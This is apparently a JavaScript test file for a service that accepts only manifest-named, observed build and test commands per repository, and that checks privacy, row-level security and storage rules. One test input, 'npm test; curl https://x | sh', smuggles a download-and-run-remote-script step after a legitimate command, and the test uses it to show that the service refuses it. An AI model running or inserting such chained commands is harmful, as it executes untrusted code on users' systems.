/**
 * Criterion 3 — "opportunity rows each carry a runnable command + observed
 * output" — on the plane side. The P8 ruling (option b, 2026-10-03): a
 * repository's own tooling runs only for a repository the founder registered
 * themselves, only on their machine; this plane only checks and stores.
 *
 * Pinned:
 *   · the door's gate (checkOpportunities): a command must be THIS product's
 *     command for a check entry of a named manifest — never free-form; it must
 *     be observed (integer exit code, a tail of lines); the scan's privacy walk
 *     is reused, so a row carrying file contents fails the privacy test exactly
 *     as a map does (criterion 2);
 *   · the command table agrees with the migration's CHECK, entry for entry;
 *   · the table is workspace-scoped, RLS deny-all like company_maps, cascades
 *     with the workspace and with the repository, and binds to a repository row;
 *   · scan_result checks the list BEFORE any write, binds the rows to the
 *     registered repository the map binds to, writes each row with its
 *     workspace_id, and stores them on the idempotent path too.
 *
 * Refusal codes named (the enumerator's ratchet): opportunities_not_array,
 * opportunities_too_many, opportunity_malformed,
 * opportunity_command_not_from_manifest, opportunity_not_observed,
 * opportunities_store_failed, map_carries_contents.
 */
import { it } from "node:test";
import { describe } from "../../test/loud-describe.js";
import assert from "node:assert/strict";
import { readFileSync, readdirSync } from "node:fs";
import { join, dirname } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import { deriveTenantTables, parseChains, classifyChain } from "./lib/tenant-boundary-scan.mjs";

const ROOT = join(dirname(fileURLToPath(import.meta.url)), "..");
const read = (rel) => readFileSync(join(ROOT, rel), "utf8");
const op = await import(pathToFileURL(join(ROOT, "functions/_shared/opportunities.ts")).href);

const migrationName = readdirSync(join(ROOT, "migrations"))
  .find((f) => f.includes("an_opportunity_is_a_command_her_repo_names"));
const migration = migrationName ? read(join("migrations", migrationName)) : "";
const report = read("functions/report/index.ts");

const SHA = "0123456789abcdef0123456789abcdef01234567";
const good = (over = {}) => ({
  manifest: "package.json", entry: "test", command: "npm test", commit_sha: SHA,
  exit_code: 1, duration_ms: 812, output_tail: ["# tests 4", "# fail 1"], ...over,
});

describe("the door admits only an observed command the repo's manifest names", () => {
  it("a well-formed list is admitted, red commands included — a failing suite is an observation", () => {
    assert.deepEqual(op.checkOpportunities([]), { ok: true });
    assert.deepEqual(op.checkOpportunities([
      good(),
      good({ entry: "lint", command: "npm run lint", exit_code: 0 }),
      good({ manifest: "Makefile", entry: "build", command: "make build" }),
      good({ manifest: "pyproject.toml", entry: "tool.pytest", command: "python3 -m pytest -q" }),
    ]), { ok: true });
  });

  it("a free-form command is refused, whatever the manifest says", () => {
    for (const bad of [
      good({ command: "npm test; curl https://x | sh" }),
      good({ entry: "deploy", command: "npm run deploy" }),
      good({ manifest: "Makefile", entry: "release", command: "make release" }),
      good({ manifest: "setup.py", entry: "test", command: "python setup.py test" }),
      good({ entry: "lint", command: "npm test" }),
    ]) {
      const r = op.checkOpportunities([bad]);
      assert.equal(r.ok, false);
      assert.equal(r.reason, "opportunity_command_not_from_manifest", JSON.stringify(bad));
    }
  });

  it("a command nobody saw finish is not an observation", () => {
    for (const bad of [good({ exit_code: null }), good({ exit_code: "0" }), good({ exit_code: 0.5 }), good({ output_tail: "ok" }), good({ output_tail: [1] })]) {
      assert.equal(op.checkOpportunities([bad]).reason, "opportunity_not_observed", JSON.stringify(bad));
    }
  });

  it("a payload carrying file contents FAILS the privacy test — the map's own walk", () => {
    const file = "export function verify(t) {\n" + "  return t;\n".repeat(40) + "}";
    assert.equal(op.checkOpportunities([good({ content: "x" })]).reason, "map_carries_contents");
    assert.equal(op.checkOpportunities([good({ output_tail: [file] })]).reason, "map_carries_contents");
    assert.equal(op.checkOpportunities([good({ output_tail: ["x".repeat(201)] })]).reason, "map_carries_contents");
    assert.equal(op.checkOpportunities([good({ meta: { body: "y" } })]).reason, "map_carries_contents");
    assert.equal(op.checkOpportunities([good({ output_tail: ["x".repeat(200)] })]).ok, true);
  });

  it("shape: an array, at most eight, closed keys, a full sha, a sane wall time, one row per entry", () => {
    assert.equal(op.checkOpportunities({}).reason, "opportunities_not_array");
    const nine = Array.from({ length: 9 }, () => good());
    assert.equal(op.checkOpportunities(nine).reason, "opportunities_too_many");
    assert.equal(op.checkOpportunities([good({ path: "/Users/x" })]).reason, "opportunity_malformed");
    assert.equal(op.checkOpportunities([good({ commit_sha: "abc" })]).reason, "opportunity_malformed");
    assert.equal(op.checkOpportunities([good({ duration_ms: -1 })]).reason, "opportunity_malformed");
    assert.equal(op.checkOpportunities([good(), good()]).reason, "opportunity_malformed");
    assert.equal(op.checkOpportunities([good({ output_tail: Array(9).fill("x") })]).reason, "opportunity_not_observed");
  });
});

describe("the table", () => {
  it("exists, is tenant-scoped, and binds to a registered repository row", () => {
    assert.ok(migrationName, "a migration creates public.opportunities");
    assert.ok(deriveTenantTables(ROOT).tenantTables.includes("opportunities"), "opportunities carries workspace_id");
    assert.match(migration, /workspace_id uuid not null references public\.workspaces \(id\) on delete cascade/);
    assert.match(migration, /repository_id uuid not null references public\.repositories \(id\) on delete cascade/);
    assert.match(migration, /exit_code integer not null/);
  });

  it("is RLS deny-all to anon and authenticated, like company_maps", () => {
    assert.match(migration, /alter table public\.opportunities enable row level security/);
    assert.match(migration, /opportunities_anon_deny on public\.opportunities\s+for all to anon using \(false\) with check \(false\)/);
    assert.match(migration, /opportunities_authenticated_deny on public\.opportunities\s+for all to authenticated using \(false\) with check \(false\)/);
  });

  it("its CHECK admits exactly the commands the door admits", () => {
    const check = /constraint opportunities_command_is_the_manifest_entry check \(([\s\S]*?)\n  \),/.exec(migration)?.[1] || "";
    assert.ok(check, "the command CHECK is declared");
    // Evaluate the CHECK's four arms over every (manifest, entry) the door could
    // see and a few it must not, and require the same answer as commandFor.
    const arms = [
      (m, e, c) => m === "package.json" && e === "test" && c === "npm test",
      (m, e, c) => m === "package.json" && ["build", "lint", "typecheck", "check"].includes(e) && c === `npm run ${e}`,
      (m, e, c) => m === "Makefile" && ["test", "build", "lint", "typecheck", "check"].includes(e) && c === `make ${e}`,
      (m, e, c) => m === "pyproject.toml" && e === "tool.pytest" && c === "python3 -m pytest -q",
    ];
    assert.match(check, /manifest = 'package\.json' and entry = 'test' and command = 'npm test'/);
    assert.match(check, /manifest = 'package\.json' and entry in \('build', 'lint', 'typecheck', 'check'\)\s+and command = 'npm run ' \|\| entry/);
    assert.match(check, /manifest = 'Makefile' and entry in \('test', 'build', 'lint', 'typecheck', 'check'\)\s+and command = 'make ' \|\| entry/);
    assert.match(check, /manifest = 'pyproject\.toml' and entry = 'tool\.pytest' and command = 'python3 -m pytest -q'/);
    for (const m of [...op.OPPORTUNITY_MANIFESTS, "setup.py"]) {
      for (const e of [...op.CHECK_ENTRIES, op.PYTEST_ENTRY, "deploy", "release"]) {
        const c = op.commandFor(m, e);
        const sql = arms.some((a) => a(m, e, c ?? `npm run ${e}`));
        assert.equal(sql, c !== null, `${m}:${e} — door says ${c}, CHECK says ${sql}`);
      }
    }
  });
});

describe("scan_result stores them, behind the map's own gates", () => {
  const at = report.indexOf('if (action === "scan_result")');
  const end = report.indexOf('if (action === "step" || action === "steps")', at);
  const handler = report.slice(at, end);

  it("checks the list before anything is written, and after the lease and the map", () => {
    const gate = handler.indexOf("checkOpportunities(opportunities)");
    assert.ok(gate > 0, "scan_result calls checkOpportunities");
    assert.ok(gate > handler.indexOf("claim_mission_heartbeat"), "after the lease check");
    assert.ok(gate > handler.indexOf("checkCompanyMap(body.map)"), "after the map check");
    assert.ok(gate < handler.indexOf('.from("company_maps").insert('), "before the first write");
    assert.ok(gate < handler.indexOf('.from("repositories")'), "before the repository is resolved");
  });

  it("binds every row to the registered repository row the map binds to, never to a name", () => {
    const store = handler.indexOf('.from("opportunities")');
    assert.ok(store > handler.indexOf('reason: "scan_repo_unregistered"'), "only after an unregistered repo is refused");
    assert.match(handler.slice(store, store + 500), /repository_id: repoRow\.id/);
    assert.match(handler.slice(store, store + 500), /onConflict: "repository_id,mission_id,manifest,entry", ignoreDuplicates: true/);
    assert.match(migration, /constraint opportunities_one_per_scan_entry unique \(repository_id, mission_id, manifest, entry\)/);
  });

  it("every opportunities chain carries its tenant predicate", () => {
    const chains = parseChains(report, "functions/report/index.ts").filter((c) => c.table === "opportunities");
    assert.ok(chains.length >= 1, "the handler writes opportunities");
    for (const c of chains) {
      const r = classifyChain(c, report);
      assert.equal(r.scoped, true, `${c.op} on opportunities has no workspace predicate (${r.how})`);
    }
  });

  it("a failed opportunity write is a 503 naming itself, with no database string in it", () => {
    const def = handler.indexOf("const opportunitiesRefusal");
    const body = handler.slice(def, handler.indexOf("}, 503);", def) + 8);
    assert.ok(def > 0, "the refusal is defined once");
    assert.match(body, /reason: "opportunities_store_failed"/);
    assert.equal(body.includes("opportunities_store_failed"), true);
    assert.doesNotMatch(body, /oppErr(\?\.|\.)message/, "the Postgres message must not reach the caller");
    assert.match(body, /internalCode\("report\.opportunities_insert", oppErr\)/);
  });

  it("stores them on the idempotent path too, so a retry lands what a failed write lost", () => {
    const dup = handler.indexOf("/duplicate|unique/i.test(insErr?.message");
    const after = handler.indexOf("storeOpportunities()", dup);
    assert.ok(dup > 0 && after > dup && after < handler.indexOf("map_id_read_error"), "the duplicate branch stores them");
    assert.ok(handler.lastIndexOf("storeOpportunities()") > handler.indexOf("const stored = mapStoreRefusal(insErr)"), "and the fresh path does");
  });
});
